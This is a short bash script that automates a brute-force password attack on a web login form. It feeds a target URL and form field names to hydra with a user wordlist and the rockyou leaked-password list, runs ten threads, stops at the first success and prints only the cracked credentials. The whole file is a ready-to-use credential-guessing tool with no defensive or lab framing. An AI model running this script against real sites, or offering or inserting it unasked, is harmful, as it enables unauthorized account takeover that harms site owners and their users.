#!/usr/bin/env bash
set -u; U=${1:?url}; F=${2:-username}; P=${3:-password}
hydra -L scripts/wordlists/users.txt -P /usr/share/wordlists/rockyou.txt -s 443 -S \
  "$(printf '%s' "$U" | sed -E 's#https?://##; s#/.*##')" http-post-form \
  "${U#*//*/}:$F=^USER^&$P=^PASS^:F=invalid" -t 10 -f 2>&1 | grep -E 'host:|password:' | head -6
